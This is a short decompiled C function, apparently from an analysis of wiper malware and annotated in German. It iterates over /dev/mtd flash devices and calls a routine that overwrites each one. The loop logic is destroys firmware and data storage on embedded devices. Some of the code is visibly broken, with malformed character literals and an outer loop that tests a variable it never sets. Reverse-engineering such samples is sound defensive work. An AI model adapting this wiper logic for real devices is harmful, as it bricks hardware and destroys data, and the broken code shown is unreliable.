/*
Durch /dev/mtd iterieren und alles löschen. 
*/
void FUN_IterierenDevMTDUndAlleUeberschreiben(void)

{
  byte bVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  int in_a3;
  byte cVar4;
  byte bVar5;
  undefined4 local_28;
  undefined4 local_24;
  undefined2 local_20;
  undefined1 local_1e;
  
  local_28 = 0x2f646576; // /dev
  uVar2 = 0x2f6d7464; // /mtd
  local_28 = local_28 + uVar2;
  cVar4 = '0x31';
 
  do {
    local_20 = CONCAT11(local_28, cVar4); //
    FUN_DevMTDXueberschreiben(&local_28,uVar2,uVar3,in_a3);
    cVar4 = cVar4 + '\x01';
  } while (cVar4 != ':');
  bVar5 = '0x31';
  do {
    cVar4 = '0x31';
    
    do {
      local_20 = CONCAT11(CONCAT11(local_28,bVar5),cVar4);
      FUN_DevMTDXueberschreiben(&local_28,uVar2,uVar3,in_a3);
      cVar4 = cVar4 + '\x01';
    } while (cVar4 != ':');
    bVar5 = bVar5 + '\x01';;
  } while (bVar1 != 0x3a);
  return;
}

